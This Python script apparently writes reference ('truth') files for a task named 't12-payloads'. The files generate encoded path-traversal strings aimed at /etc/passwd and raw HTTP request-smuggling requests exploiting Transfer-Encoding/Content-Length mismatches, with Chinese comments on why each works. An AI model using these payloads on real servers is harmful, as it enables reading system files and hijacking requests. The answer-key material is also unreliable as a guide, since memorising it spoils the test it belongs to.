import sys
from pathlib import Path

sys.stdout.reconfigure(encoding="utf-8")
JOB = Path(__file__).resolve().parent / "jobs" / "t12-payloads"

S3 = '''"""String values for a file-name field."""


def generate(n: int = 20) -> list[str]:
    """Each escapes /var/www/static after one unquote."""
    forms = [
        "..%2f..%2f..%2fetc/passwd",
        "..%2F..%2F..%2Fetc/passwd",
        "%2e%2e%2f%2e%2e%2fetc/passwd",
        "%252e%252e%252f%252e%252e%252fetc/passwd",
        "....%2f....%2f....%2fetc/passwd",
        "..%5c..%5c..%5cetc%5cpasswd",
        "..;/..;/..;/etc/passwd",
        "%2e%2e%5c%2e%2e%5cetc%5cpasswd",
        "..%c0%ae..%c0%aeetc/passwd",
        "%2E%2E%2F%2E%2E%2Fetc/passwd",
    ]
    return [forms[i % len(forms)] for i in range(n)]
'''

S5 = '''"""Raw HTTP request strings for a proxy test."""


def generate(n: int = 20) -> list[str]:
    """TE hidden from the back end, CL visible to it."""
    seeds = [
        # TE 后带空格 -> 后端认不出 TE，按 CL 读
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding: chunked \\r\\nContent-Length: 5\\r\\n\\r\\n0\\r\\n\\r\\nG",
        # TE 值带非法 token -> 后端忽略
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding: xchunked\\r\\nContent-Length: 5\\r\\n\\r\\n0\\r\\n\\r\\nG",
        # 双 CL
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nContent-Length: 5\\r\\nContent-Length: 6\\r\\n\\r\\nhello",
        # TE 正常，但 body 长度与 CL 不符（chunked 结束点早于 CL）
        "POST / HTTP/1.1\\r\\nHost: x\\r\\nTransfer-Encoding: chunked\\r\\nContent-Length: 20\\r\\n\\r\\n0\\r\\n\\r\\nG",
    ]
    return [seeds[i % len(seeds)] for i in range(n)]
'''

for name, code in (("s3", S3), ("s5", S5)):
    (JOB / "truth" / f"{name}.py").write_text(code, encoding="utf-8")
    print("wrote", name)
